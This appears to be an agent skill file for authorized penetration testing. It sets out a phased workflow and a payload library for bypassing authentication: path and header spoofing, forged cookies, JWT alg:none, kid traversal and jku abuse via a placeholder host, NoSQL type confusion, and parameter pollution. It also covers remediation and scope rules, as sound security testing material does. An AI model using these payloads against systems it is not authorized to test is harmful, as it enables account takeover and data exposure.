---
skill: authentication-bypass
name: Authentication Bypass Testing (Orchestrator)
version: 1.0.0
category: authentication
severity: critical
owasp: [A07:2021]
cwe: [CWE-287, CWE-306, CWE-288, CWE-639]
tags: [vapt, auth, bypass, orchestrator]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, auth_flow, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Authentication Bypass (Orchestrator)

## Purpose
Consolidated orchestration of authentication bypass testing — maps
every protected endpoint, tests bypass categories in priority order,
and cross-references the specialist skills for deeper testing. Use
this as the entry point for an authentication bypass assessment.

**Cross-references** (do not duplicate — call those skills for deep
testing):
- `20-weak-authentication-mechanism.md` — JWT attacks, client-side
  flags, `alg:none`, path bypass, method bypass.
- `30-improper-authentication.md` — race conditions, alternate paths,
  state-machine abuse, cache bypass.
- `31-default-credentials.md` — vendor defaults.
- `32-authentication-logic-flaws.md` — type confusion, step skipping,
  parameter pollution.
- `48-session-fixation.md` — session fixation.
- `49-improper-logout.md` — post-logout session replay.
- `46-cross-site-websocket-hijacking.md` — WS auth bypass.

## When to Use
- Entry point for any authentication bypass assessment.
- After authentication set (`19`–`32`) and client-side set
  (`42`–`46`) are loaded — this orchestrator orders them.
- When the client says "check if I can bypass auth" without specifics.
- When a protected resource exists but its auth is suspected weak.

## Preconditions & Signals
- Any protected resource (API, page, action).
- Any auth flow (login, MFA, SSO, token).
- Any endpoint returning `401`, `403`, or redirecting to login.
- Any endpoint that returns user data or allows actions.

## Agent Workflow

### Phase 0 — Inventory
1. **Enumerate all endpoints** via `get_sitemap` + `get_proxy_history`.
2. **Classify each endpoint**:
   - Public (200 without auth)
   - Protected (401/403 without auth)
   - Redirects to login
   - Returns data with cookie (stateful) vs token (stateless)
3. **Capture the auth flow** — every request/response in the login
   sequence (password step, MFA step, token issue).
4. **Identify auth mechanism** — cookie, JWT, opaque token, Basic,
   OAuth, SAML, API key, mTLS.
5. **Record trust boundaries** — every client-controlled value that
   could be trusted: cookies, headers, JWT claims, body fields,
   query params, path variants.

### Phase 1 — Unauthenticated access (no creds)
6. **Direct access** — request protected endpoints with no auth;
   expect 401/403/redirect. If 200 with data → bypass.
7. **Method bypass** — GET/POST/PUT/PATCH/DELETE/HEAD/OPTIONS on the
   same path. Cross-ref `20-weak-authentication-mechanism`.
8. **Path variants** — `/admin`, `/admin/`, `/./admin`, `/Admin`,
   `/%2e/admin`, `//admin`, `/admin/..;/admin`, `/admin%00`,
   `/admin?x=1`, `/admin#`. Cross-ref `20-weak-authentication-mechanism`.
9. **Alternate endpoints** — `/api/user`, `/api/v1/user`,
   `/api/v2/user`, `/user`, `/user.json`, `/graphql`, `/ws`.
   Cross-ref `30-improper-authentication`.
10. **Deprecated / beta endpoints** — `/api/internal/user`,
    `/api/debug/user`, `/api/test/user`, `/api/dev/user`.
11. **Header spoofing** — `X-User: admin`, `X-Admin: true`,
    `X-Authenticated: true`, `X-Role: admin`, `X-Forwarded-User: admin`,
    `X-Original-URL: /admin`, `X-Rewrite-URL: /admin`,
    `X-Forwarded-For: 127.0.0.1`,
    `X-Forwarded-Host: localhost`. Cross-ref
    `20-weak-authentication-mechanism` and `38-http-header-injection-v2`.
12. **Client-side flags** — cookies `authenticated=true`, `auth=1`,
    `role=admin`, `isAdmin=true`, `user=admin`. Cross-ref
    `20-weak-authentication-mechanism`.
13. **Referer-based** — `Referer: https://target/admin`.
14. **URL manipulation** — `?auth=1`, `?authenticated=true`,
    `?admin=1`, `?debug=1`. Cross-ref `32-authentication-logic-flaws`.
15. **Direct object access** — `/api/user/1`, `/api/order/2` — is
    auth enforced on the object? Cross-ref `30-improper-authentication`
    and IDOR testing.

### Phase 2 — Bypass with valid creds (partial auth)
16. **Step skipping** — skip password step, skip MFA step, skip email
    verification. Cross-ref `32-authentication-logic-flaws`.
17. **Step reordering** — send step 2 before step 1, send step 1 twice
    with different users, send step 3 without step 2.
18. **State cookie manipulation** — decode any client-side state
    cookie (JWT, base64 JSON); modify `mfa_verified`, `stage`,
    `auth_level`, `role`, `is_admin`; re-encode. Cross-ref
    `20-weak-authentication-mechanism` and `25-mfa-bypass`.
19. **Session fixation** — set session ID before login, log in,
    confirm whether attacker session becomes authenticated. Cross-ref
    `48-session-fixation`.
20. **MFA bypass** — see `25-mfa-bypass` for the full set.
21. **JWT attacks** — `alg:none`, algorithm confusion (RS256→HS256),
    weak HMAC secret, `kid` injection, `jku`/`x5u` abuse, expired token
    acceptance, claim tampering. Cross-ref
    `20-weak-authentication-mechanism`.
22. **Type confusion** — `{"password": true}`, `{"password": null}`,
    `{"password": ["admin"]}`, `{"password": {"$ne": ""}}` (NoSQL).
    Cross-ref `32-authentication-logic-flaws` and
    `37-nosql-injection-v2`.
23. **Parameter pollution** — `?user=admin&user=user`,
    `{"user":"admin","user":"user"}`, array values. Cross-ref
    `32-authentication-logic-flaws`.
24. **Empty / null handling** — empty password, null password, missing
    password field. Cross-ref `32-authentication-logic-flaws`.
25. **Case / unicode normalisation** — `Admin` vs `admin`, Turkish
    `İ`, Cyrillic `а`, zero-width chars. Cross-ref
    `32-authentication-logic-flaws`.

### Phase 3 — Bypass with valid creds (post-auth escalation)
26. **Privilege escalation** — login as low-priv user, access
    admin endpoints. Cross-ref `30-improper-authentication`.
27. **Role manipulation** — modify role cookie/claim; access
    admin panel.
28. **Cross-user access** — login as user A, access user B's
    resources (IDOR). Cross-ref `30-improper-authentication`.
29. **Token in alternate context** — capture a token, use in a
    different context (different IP, different UA, different
    origin). Cross-ref `30-improper-authentication` and
    `46-cross-site-websocket-hijacking`.
30. **API vs web divergence** — auth on web endpoint, no auth on
    API endpoint. Cross-ref `30-improper-authentication`.

### Phase 4 — Session / token lifecycle
31. **Logout** — replay session after logout. Cross-ref
    `49-improper-logout`.
32. **Password change** — does old session still work? Cross-ref
    `49-improper-logout`.
33. **MFA change** — does old session still work? Cross-ref
    `49-improper-logout`.
34. **Remember-me** — replay after logout, after password change.
    Cross-ref `29-insecure-remember-me`.
35. **Token expiry** — wait past expiry; does token still work?
    Cross-ref `28-predictable-session-tokens`.
36. **Concurrent sessions** — logout on device A; does device B
    still work? Cross-ref `49-improper-logout`.

### Phase 5 — Race / TOCTOU
37. **Race login** — send two login requests in parallel with
    different credentials; observe if one succeeds due to shared
    state. Cross-ref `32-authentication-logic-flaws`.
38. **Race MFA** — race between MFA verify and session issue.
    Cross-ref `25-mfa-bypass`.
39. **Race password change** — race between password change and
    login. Cross-ref `32-authentication-logic-flaws`.

### Phase 6 — Client-side / cross-origin
40. **CORS misconfiguration** — see `43-cors-misconfiguration`.
41. **XSSI** — see `42-cross-site-script-inclusion`.
42. **CSWSH** — see `46-cross-site-websocket-hijacking`.
43. **CSRF** — see separate CSRF skill (not in this set).
44. **Clickjacking** — see `44-clickjacking`.

### Phase 7 — Default / weak credentials
45. **Default credentials** — see `31-default-credentials`.
46. **Weak password policy** — see `19-weak-password-policy`.
47. **Brute-force protection** — see `22-brute-force-protection-bypass`.
48. **Account lockout** — see `23-missing-account-lockout`.
49. **Username enumeration** — see `21-username-enumeration`.
50. **Credential stuffing** — see `47-credential-stuffing`.

### Phase 8 — Logic
51. **State machine** — every state transition in the auth flow.
    Cross-ref `32-authentication-logic-flaws`.
52. **Business logic** — skip payment, skip email verification,
    skip terms acceptance. Cross-ref `32-authentication-logic-flaws`.
53. **OAuth / SAML / OIDC** — flow manipulation (state, redirect_uri,
    scope, token exchange). If OAuth/SAML is in scope, load
    OAuth/SAML skills (not in this set).

### Phase 9 — Documentation
54. **Consolidate** all findings across phases.
55. **Deduplicate** — the same bypass may appear in multiple phases;
    report once with the full impact.
56. **Prioritize** — critical: auth bypass; high: privilege escalation;
    medium: session lifecycle issues.
57. **Write `findings.json`** with all findings; write PoCs to `poc/`;
    write evidence to `evidence/`.

## Payload Library (consolidated quick-reference)

**Unauthenticated access probes**
```http
GET /admin HTTP/1.1
GET /admin/ HTTP/1.1
GET /./admin HTTP/1.1
GET /Admin HTTP/1.1
GET /%2e/admin HTTP/1.1
GET //admin HTTP/1.1
GET /admin/..;/admin HTTP/1.1
GET /admin%00 HTTP/1.1
GET /admin?x=1 HTTP/1.1
GET /admin# HTTP/1.1
HEAD /admin HTTP/1.1
OPTIONS /admin HTTP/1.1
```

**Alternate endpoints**
```
/api/user
/api/v1/user
/api/v2/user
/api/internal/user
/api/debug/user
/api/test/user
/api/dev/user
/user
/user.json
/user.xml
/graphql
/ws
```

**Header spoofing**
```http
X-User: admin
X-Admin: true
X-Authenticated: true
X-Role: admin
X-Auth-Token: <any>
X-Forwarded-User: admin
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Forwarded-Proto: https
X-Custom-IP-Authorization: 127.0.0.1
```

**Client-side flags**
```
Cookie: authenticated=true
Cookie: auth=1
Cookie: role=admin
Cookie: isAdmin=true
Cookie: user=admin
Cookie: mfa_verified=true
Cookie: auth_level=2
Cookie: stage=complete
```

**JWT payloads**
```
Header: {"alg":"none","typ":"JWT"} + payload + "."       (alg:none)
Header: {"alg":"HS256","typ":"JWT"} + HMAC(public_key)   (confusion)
Header: {"alg":"HS256","kid":"../../dev/null"}           (kid injection)
Header: {"alg":"RS256","jku":"https://COLLAB/jwks.json"} (jku abuse)
Payload: {"sub":"admin"}                                 (claim tampering)
Payload: {"role":"admin"}                                (claim tampering)
Payload: {"exp":9999999999}                              (expired)
```

**Step skipping**
```http
GET  /dashboard (after password step, before MFA)
POST /mfa/verify {"otp":"000000"} (without login)
POST /login {"username":"x","password":"x","step":2}
```

**Type confusion**
```json
{"password": 123456}
{"password": true}
{"password": null}
{"password": [""]}
{"password": {}}
{"password": {"$ne": ""}}
{"username": ["admin","user"], "password": ["x","y"]}
```

**Parameter pollution**
```
?user=admin&user=user
?user=user&user=admin
?user[]=admin&user[]=user
{"user":"admin","user":"user"}
{"user":["admin","user"]}
```

**Race condition**
```
Two concurrent POSTs to /login with different users.
(Use Burp Repeater "Send group in parallel" or Turbo Intruder.)
```

**Case / unicode**
```
username=Admin&password=x
username=ADMIN&password=x
username=admİn&password=x       (Turkish İ)
username=admın&password=x       (Turkish ı)
username=аdmin&password=x       (Cyrillic а)
username=admin\u200b&password=x (zero-width space)
username=admin\u0000&password=x (null byte)
```

**State cookie manipulation**
```
Cookie: mfa_verified=true
Cookie: auth_level=2
Cookie: stage=complete
Cookie: authenticated=true
```

**Referer-based**
```http
Referer: https://target/admin
Referer: https://target/admin/secret
```

**URL manipulation**
```
?auth=1
?authenticated=true
?admin=1
?debug=1
?role=admin
?isAdmin=true
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Protected resource returns 200 without auth | Bypass confirmed |
| Alternate endpoint returns 200 without auth | Bypass confirmed |
| Header spoofing grants access | Bypass confirmed |
| Client-side flag grants access | Bypass confirmed |
| JWT `alg:none` accepted | Critical bypass |
| Step skipping works | Bypass confirmed |
| Type confusion grants access | Bypass confirmed |
| Race condition grants access | Bypass confirmed |
| Role manipulation grants admin access | Privilege escalation |
| Cross-user access (IDOR) | AuthZ bypass |

## False Positives
- Resource is genuinely public.
- Resource returns 200 but content is empty/placeholder.
- Response is cached from another user (test with cache-buster).
- WAF blocks the probe (retry with encoding).
- Resource requires CSRF token that you didn't send.
- Resource requires custom header you didn't send.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate all endpoints and
  auth flows.
- `send_http1_request` for each probe; maintain cookie jar consistency.
- `send_http2_request` for HTTP/2-specific paths (HPACK, request
  smuggling adjacent).
- `set_active_editor_contents` for Repeater workflows; use with
  Intruder via `set_task_execution_engine_state` for parallel race
  tests.
- `send_burp_collaborator` for OOB confirmation (e.g., JWT `jku`
  callbacks, XSSI exfil).
- `get_burp_collaborator_interactions` to confirm.

## Reporting
For each finding: endpoint, bypass category, payload, request/response
evidence, protected resource accessed, impact, CVSS. Cross-reference the
specialist skill that provided the deep test.

## Remediation
- Enforce auth centrally in middleware; deny by default.
- Cover every endpoint, method, and path variant.
- Canonicalise paths; reject unknown headers.
- Never trust client-provided auth flags or role claims.
- JWT: reject `alg:none`, pin algorithm, strong key, validate `kid`
  against allowlist, no `jku`/`x5u`, short expiry, blacklist on logout.
- Server-side session state; rotate session on login and privilege
  change.
- Require MFA for sensitive operations; enforce step order.
- Strict type checking on all inputs; reject unknown fields.
- Use parameterised queries.
- Rate limit; lockout with recovery.
- Consistent error messages.
- CSRF tokens for state-changing operations.
- `CSP`, `X-Frame-Options`, `SameSite` cookies.
- Remove deprecated/debug endpoints.
- Log and alert on bypass attempts.

## Safety & Rules
- Authorized scope only.
- Test only with provided test accounts.
- Do not access real user data; stop at proof.
- Do not hijack real user sessions.
- Do not exfiltrate real tokens/data.
- Do not use real credential corpora.
- Do not run `DROP`/`DELETE`/`UPDATE`/`INSERT` in race tests.
- Clean up test artifacts, sessions, and cookies.
- Log every request.
- Stop at proof; do not pivot.

## References
- OWASP ASVS V2/V3
- CWE-287 / CWE-306 / CWE-288 / CWE-639
- PortSwigger: "Authentication" and "Authorization" research
- James Kettle: "HTTP/2" and "race condition" research
- OWASP WSTG: "Authentication Testing"